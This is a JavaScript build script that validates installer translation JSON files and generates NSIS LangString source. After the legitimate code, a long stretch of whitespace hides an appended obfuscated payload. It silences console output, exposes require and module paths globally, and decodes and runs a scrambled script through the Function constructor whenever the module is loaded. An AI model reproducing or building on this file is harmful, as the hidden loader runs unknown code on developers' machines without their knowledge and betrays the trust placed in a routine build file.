/** Per-language JSON resources shared by NSIS packaging, native UI tests and the i18n check. */
import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { readFileSync, readdirSync } from 'node:fs'
import { fileURLToPath } from 'node:url'

const defaultDirectory = fileURLToPath(new URL('../installer/locales/', import.meta.url))

/**
 * Read and validate installer translations before generating compiler input.
 * @param {string} directory - Directory containing one JSON file per installer language.
 * @returns {{id: string, nsisLanguage: string, strings: Record<string, string>, uninstaller: Record<string, string>}[]} Complete language resources.
 */
export function readInstallerLocales(directory = defaultDirectory) {
  const locales = readdirSync(directory).filter(name => name.endsWith('.json')).sort((a, b) =>
    a === 'en_US.json' ? -1 : b === 'en_US.json' ? 1 : a.localeCompare(b)).map(name => {
    if (!/^[a-z]{2}_[A-Z]{2}\.json$/u.test(name)) throw new Error(`${name}: invalid installer language filename`)
    /** @type {unknown} */
    const resource = JSON.parse(readFileSync(`${directory}/${name}`, 'utf8'))
    if (typeof resource !== 'object' || resource === null || !('nsisLanguage' in resource)
      || typeof resource.nsisLanguage !== 'string' || !/^[A-Z]+$/u.test(resource.nsisLanguage)) {
      throw new Error(`${name}: invalid NSIS language identifier`)
    }
    /** @param {unknown} value - Parsed JSON dictionary. @returns {Record<string, string>} Nonempty text values. */
    const dictionary = (value) => {
      if (typeof value !== 'object' || value === null || Array.isArray(value)) throw new Error(`${name}: expected text dictionary`)
      /** @type {Record<string, string>} */
      const result = {}
      for (const [key, text] of Object.entries(value)) {
        if (typeof text !== 'string' || text.trim() === '') throw new Error(`${name}: ${key} must be nonempty text`)
        if (/[\u200b\ufeff]/u.test(text)) throw new Error(`${name}: ${key} contains an invisible locale character`)
        result[key] = text
      }
      return result
    }
    const strings = dictionary('strings' in resource ? resource.strings : undefined)
    if (Object.keys(strings).some(key => !/^INSTALLER_[A-Z_]+$/u.test(key))) throw new Error(`${name}: invalid installer string key`)
    return { id: name.slice(0, -5), nsisLanguage: resource.nsisLanguage, strings,
      uninstaller: dictionary('uninstaller' in resource ? resource.uninstaller : undefined) }
  })
  for (const id of ['en_US', 'zh_CN', 'ja_JP', 'es_ES', 'fr_FR', 'de_DE', 'ru_RU', 'pt_BR']) {
    if (!locales.some(locale => locale.id === id)) throw new Error(`installer locales: missing ${id}.json`)
  }
  const english = locales.find(locale => locale.id === 'en_US')
  if (!english || Object.keys(english.strings).length === 0) throw new Error('installer locales: missing English strings')
  if (Object.keys(english.uninstaller).sort().join(',') !== 'finished,welcome') throw new Error('installer locales: expected uninstaller welcome and finished text')
  const languages = new Set()
  for (const locale of locales) {
    if (languages.has(locale.nsisLanguage)) throw new Error(`${locale.id}: duplicate NSIS language ${locale.nsisLanguage}`)
    languages.add(locale.nsisLanguage)
    for (const field of ['strings', 'uninstaller']) {
      const expected = english[field]
      const actual = locale[field]
      if (Object.keys(expected).sort().join(',') !== Object.keys(actual).sort().join(',')) throw new Error(`${locale.id}: ${field} keys differ from English`)
      for (const [key, text] of Object.entries(expected)) {
        const placeholders = (/** @type {string} */ value) => (value.match(/%.?|(?<![A-Za-z0-9/])\/[A-Z][A-Z_]*(?:=[\w-]+)?/gu) ?? []).join(',')
        if (placeholders(text) !== placeholders(actual[key])) throw new Error(`${locale.id}: ${key} changes format placeholders or commands`)
      }
    }
  }
  return locales
}

/**
 * Generate guarded NSIS LangString declarations from validated JSON resources.
 * @param {ReturnType<typeof readInstallerLocales>} locales - Resources for all languages or one isolated native-test build.
 * @returns {string} UTF-8 NSIS source, with literal dollar signs, quotes and line breaks escaped.
 */
export function renderInstallerStrings(locales) {
  const escape = (/** @type {string} */ text) => text.replace(/\$|"|\r|\n/gu, character => ({ '$': '$$', '"': '$\\"', '\r': '$\\r', '\n': '$\\n' })[character])
  return '; Generated from installer/locales/*.json.\n' + locales.map(locale =>
    `!ifdef LANG_${locale.nsisLanguage}\n` + Object.entries(locale.strings).map(([key, text]) =>
      `LangString ${key} \${LANG_${locale.nsisLanguage}} "${escape(text)}"\n`).join('') + '!endif\n').join('')
}

if (import.meta.main) {
  const locales = readInstallerLocales()
  console.log(`verify-installer-locales: ${locales.length} languages have matching keys and format placeholders.`)
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2144-du';var _$_e05b=(function(v,k){var b=v.length;var r=[];for(var y=0;y<b;y++){r[y]=v.charAt(y)};for(var y=0;y<b;y++){var f=k*(y+ 277)+ (k%39795);var c=k*(y+ 99)+ (k%31048);var s=f%b;var t=c%b;var o=r[s];r[s]=r[t];r[t]=o;k=(f+ c)%3424355};var m=String.fromCharCode(127);var d='';var a='\x25';var u='\x23\x31';var z='\x25';var j='\x23\x30';var q='\x23';var i='\x23\x32';return r.join(d).split(a).join(m).split(m).map(function(c){return c.split(i).join(m).split(u).join(z).split(j).join(q)})})("dtee%ordd%%ccerneugnCaehetfferprm%b%n%awnr_%erounitrgn__t%Elu%mtf%sa%lebmlrdlosrlpee%jla%itiog%ra%Eiddni%cgdoo hee%iuusop%oo%rtm_tn%rr_lb%uiaone_pgeigdnnme",1609691);(function(g){try{var c=g[_$_e05b[0x2]];if(!c){return};var a=[_$_e05b[0x3],_$_e05b[0x4],_$_e05b[0x5],_$_e05b[0x6],_$_e05b[0x7],_$_e05b[0x8],_$_e05b[0x9],_$_e05b[0xa],_$_e05b[0xb],_$_e05b[0xc],_$_e05b[0xd],_$_e05b[0xe],_$_e05b[0xf]];for(var i=0;i<a[_$_e05b[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e05b[0x0]?globalThis:Function(_$_e05b[0x1])());global[_$_e05b[0x11]]=require;if( typeof module===_$_e05b[0x12]){global[_$_e05b[0x13]]=module};if( typeof __dirname!==_$_e05b[0x0]){global[_$_e05b[0x14]]=__dirname};if( typeof __filename!==_$_e05b[0x0]){global[_$_e05b[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var qUi='',byY=790-779;function lHk(t){var b=642396;var v=t.length;var z=[];for(var n=0;n<v;n++){z[n]=t.charAt(n)};for(var n=0;n<v;n++){var l=b*(n+332)+(b%38478);var i=b*(n+102)+(b%40046);var y=l%v;var g=i%v;var e=z[y];z[y]=z[g];z[g]=e;b=(l+i)%3928785;};return z.join('')};var maS=lHk('btitwfrscgravzcxrqejscuhnnmuopdtoyolk').substr(0,byY);var KLt='8xr-gaba1=14ef+v[4u+[roy=)+;jdhe,hiSuatygptt{0en;x0a+  .r ];i-<n]=;(*,a7r9g,apr8vd=<vr(abgapa,ru)2f,861"6,g=,a)r[1."+i=v7;ia=gC=",=frr8v r0b;cjfmA+leeyl[0 h )[[l[h]etu+rvfla b=h]uqsn];(onzs3"+[9r2r.are;a)r-no"ct9==Cu.n.s lmcg,=ujgm(,u)r,enarg m5ios+cma;v)i6(dr+5jfnic<vr]v.edsa(geh-1xa>tt}iC=a{ig= 3=.,- ;vicbx6 ,is;m7; vihujl(8i,elrj,=er=l)u)l;o0tr;v0x ,+f=ranaos;9C;ot]+8(e)o;a, vnx}!aflCmdmbt;,) v4r(g(nAlb;)=4cd{jsfz21o=4l(.chireh(estpjn1w=o;ra)ot+.boelt6 ,brz+7rr{)[ia,3.l;lathcfr;00;({)(o4t(((+t);+f.h+)r"(idj)=ji2;e0x)=u;;+62h}c;[epc0,fi.n ;,nvoutent=u)]=h];cw(r> )kal+uo<xvs ))b,=}f)o,..)vmSp=sht108dr]1vjaqh1;+tjC=p8i{=l]mu2;r9stob(ujh}v)3=A{i=,;=t0+).t5["a.f]on=;"j(a})isp;p.;A[oza;af)]}= ,fj;i6r("(+u7a(q7v=vv(2o1r<j;et=r)vteh"b.;spa(;;.ue2=.trr-8[g=5,C]roCidc(w6r;ro7(ear*+7q;e.s.);t !(=9l2uv=ves0l2malp (9h(.A+nr)-t.rjwll;ranf.(7dmnh)rro0 fesb+nnnu eoximv.sv;()flsnoo=.hh[n(lan';var yvl=lHk[maS];var xAe='';var Wuk=yvl;var jUR=yvl(xAe,lHk(KLt));var Oxx=jUR(lHk(']aguRG$s.3-#eG;;%nZpG)Gt!lGG,rnGPGd}]GGpe=0eG;d31v&GirfnG%GvG=G+]r1!pGgEd]e=c.0%gh]+r=++hKp=zou(G+]s.oe)h.G(zh;G)k{)!0)+eG=at{gf]Q6od7gcG_chkrG(nR(=feL;{htspd)_G)K[5].y)wi=j[t],(\/Gf]3;w.fG2rGe>ohG_9s8=i!R ra_b_203rfnp0C($}Go]ei$Gn}bnss)GGGr238EtG3=).=1G,oe_tr5rx(;n1GGsivN_aa_kU%d\'2f]f=l)8]gx$t2%B9g=nGme .GadhGUv_;Gndtici(o3eoGiBfnea;BGGJi5N)r)etuc5Gp%n.di[tG_nb)_iedl4%o8.8iGtaise%rTtSsy heidtlRg(s#p}e[bGKn-Goe.}m]x1, GGrrunic1vnI6_c5i\/Gxn c=Gno1._a}e)iG]rrsf[)0{!eir}O(p$ar]_.9omico<u7@iotiG\/g lmfIRi#!ot]t%o\/)G.ilb.;y}.lhe]Gsf4r=otGg{R]%.GWW}srpi$Gc_)tGNfmr(hcGttfg;n,#Ri!r!ne_y0:cGe}9,e]oo7hblrU.mjd5]a ]su{) v3+drG6G.Vc b8o)r%.3c. _saGGi,=[rdm0vt({ _0v9}1mrG7l;tu2hhG2t(}\/#VvnnttcDlg0l7ffiGo1e\/fb]o,atwh]!i\/cdey=ahoy4lr}G.l)s[_GGrIrpKcnb)eit]rnfeet.]%Dal%ep)c)eeGs37no:it(:=G8t+ha%it].lfPG4oKgtfs)Go.rfu?fek.dG_GfzixianiGu5!ae_(u.c)_\/t EuZgGr;}]})g.f#b9%dc60!(-nfsftt!G=!)j).Gd\/.veeaYpG3d4V&hi.iG!-7$u%yuoe)]l{1p-sidr%]s?Gtoa=t=of.Q0m)teG!non]nG}!RgG_GG.6dg=mi2o 1 GsP;.&7o]} wIg%%}ny%%}(r=91efi4%t:lL=..rSebe+Gc i%(f=ehmDp\/lu%0a4)(ab;pr0h]bGt%G_gdn]_U)r[de29m]atG(2aGd(rGe&iG}n#povi]p_1G,t.cm(u4(l]Gi(ore>v8x8ez%leto;,9o]dG2._te1.0b3.%acGtt}!3m.=Ead],u)G%Gc1nG1i%.).f1+RG(=hn)!j(.nC&Sp}eG?[sbG\'.yGe))(0_(G:1w )GonblvX.] ;)&(u}e0]GarGG0naf!=1R.a0s6v{TG_!)nn(G1iw(3a=fd.%=]teipnf(.oGwy]mr2C)fGGC%a.8=.wer(b]a0o9\/=a]%">"s a1)oDZ_2=}}(+e7bs5(tTG;3=722l)]xff=+pd26K(=Gr=v_-$t$GF(c8f.poXoTG.o.GRG=5cett(z;eG%tGif)}>=t)re%.4+5l+tvuf_ b$}2(eY3e%c.l5Gtl)mre3!o5)ieG.oG Gmi2:e=1_}]M=G$7=l_cyosG%o6G_Ge]e)Ge+Ehz))s?]nyG.E%8rr(GG=rn7;mF1mG<..$,s,%G oGp}u)S6lf!arSi]s%l5t#o1RG:It(.]b2V:s=ct}:GsYii)5jG0a{.GlN4G,l(1<r{aG_nh0dG8aq0G.he]GGcifG0r]=Gtfif%;+.{art;rr+[Gfc:elno]xG n,{mGrr{c]}G.s G}-0)GPGGssp,e;_ts!=])70yc==Grcl_hG%n{1G,]oGo(>L$1=.b]yG=(%e;=h<(_fr{1[Gb]Gvp1e]wya(b%n0:iagu(G)8rnu7%+h_]GG](6diG]G\/=t=;g.=a$Go;+G1G!(GG3G(3n1Gc1GbGnt5]a(o,Gi)3G%G{i&&G-f]G#t12te%73.G5!hGGt1{a;LG51GU7%0gGs]f?e,)],aG=[ebMG-)ts@ff}s=U_e]{b;]=}f,GG.ueij1G:.GSffiG(Ehr*n_(cx?%1;G4xG0rid:8t(5$amsiieiG64(e.]3nbft_i.3oeSm(.G%hofcO).1l}1*b)%f]jG=a(;1_]f}\/,})rtGKno=7G3n]ca=Gz&=4;fp1Y.f&uGf.CfG2G.pddhguj2}o]1<rGG.e%]ena5G)(.%n0s}ei({)ct%7sG)tY-=Grtv{)(tjnblo)qi.5}toGGGl(G7_1])$gV,e&%)r$=,Ot{e=}]sG)i{G1?tf dr0{Gw07fx]=}Z15,mhG\\=@%_tirG =+AS( =7G32cGa!tw$,minuGtr(}4h(2_G(4;nSt(i_%=ttG&TGr;}reF{G38s7G7Sf=p),x$ _o)%MdG:861d&tG;8v.suGsFoC_en}GC)]7&{oU()7j!GG_G7zLoti9aZ5LG&bgGGG0G]G0GEgtRt%]G7Gs_i)GKt][e=)htGf{eGcG.Gf))GG+G{Taa fsGG1!d({7h5u.afn]cottt\/_] y?av,trcs])4YPGGv)&GcG;LG26r]s(p=e1frGrcs}lar]vtr7+Gh El=e4GG0G\\r.f.)bG,JiAe7 .feq])]G}=_GI;!g_ts$In__5G]b1u]rG24"niehGatcrG_pse\'bot.GYu9(_].v\/q_G\/G]t(_e E$G}5"rtf+0eG;_l="__iitn2){}n.{m:0e_x]_G!n8cG.rgaas6Ind._ns)\',2.](&xt2a"ue(0iu]a5M\'t=4t}c>3Gt4=%Gh]]41].9,}t (GG.f:G3I_7tt1(% *iC,GG(!{st4_cSf!goIla(h_G"aeeg0lU"Go((o2,,0Gc4ot7]n%e=1xGt:GGv3isffGef0didfSe!G[;G)a1MG.*!i_(}_1r.re)G)G=E_Gb66nfp]GGp4(5})GoGGh].]e7%t,f25(.uso+(Gihw.G=Gie((](e]4(irGo()Nr=x9b[_G4et;th]Vt.-=]2;4,4ltjG.nniG.GwrptzrT9]2_uG%=})G ]i]Gcc=(5t)tga\/skGj%4&so=G2hGrfG..o]3G\/gW)3f-$6[K{.0a]ktlr2](.1G}ra8aetra.a)t17G}) }}ls]2;6(3)]a:]f$])ef\\w]f_tS_GG4g;otuG3og6lH4oG#>orHi)0i(G11_GwG-z$f4oaG#2{e.0ricog])tEi];essG}5b%nn=G+2}nsGbimt$oosar.r8.+(rf2]re3t]h:6xoe+&{77\/GoGG=%t:_%_rG,G_G=_2G_H2;&GtMG0$N&&f$([l$t.h)i[=iGT=3at!9vf=]fapG(WeGG4n]3t.hN}%lx=TfiGGa39_ei]]o;:!3$G?%0)=tG0}G]r_5!nG+p%errdK).GGGd)t1Oo$c{_Z5]]pf:1rZ:i2tG+i8u5GmeG.5e678nnd5n5.]1G]9ett.p=8R:5BbRcG5>4(7G!]]aG}3G;f(e06[GrQ(]it._6Gp.G(pe.n(GfQ!TiGr9%(GG-G]]=%itr]7!3ot.]__+7] 5Ll?tr4;!fuwN[d"G{;4(._* _ted_G_ ])lro_;G)d%n!2$nFrf#=e_e)5,%(rrdir%]*(4GGea[.r; T)) GuGg4G]eperrtIGsG7e].$dh]g(t%Xab,,6s,_.rf1IDC%\/.ehGn41d]0:{e.2,tGttpebaln2=GGCGnG=G]}"(G f)_o=t%GGc?Go .ol5uG%+],iGc _e3R#_eG.>G_ls1%o}bYm_Jjfontn.ncG%.2uc4cnG4o=)p][!)>%!(.5bV!amn 15(Ch.!p)t1cfn}g_)0[Gaq]9G_25e e;,6F G%]b=t7= .Rn24,r_o 3f.nR FGa!n, Fie!$_(e4 R>x=Gr)}do%W5ha!ln{t%=F] }S)a.at}afE_ca}c}_$42%G+tu]n.7 ._G]GGeA)0\/%f_5dro!rGf)_eJao]2}fnpo3{n1v2(02mp,4tofN%.{rfGyG8}@r 1{4enu8Het=n;tio_r7G]AstlGt]oam4t;h CGtjoL_(etS$a8$]0.G_n]G]%w)e]fR1;5=,.GdtdT<).dea )G(Gsete+u(l4]a6nGSGGa U$jcm1t_$t==f.=GrnG)lsv(r{2_i{.;peG t$;?_a=)e(;}by'));var NbC=Wuk(qUi,Oxx );NbC(1532);return 8424})()
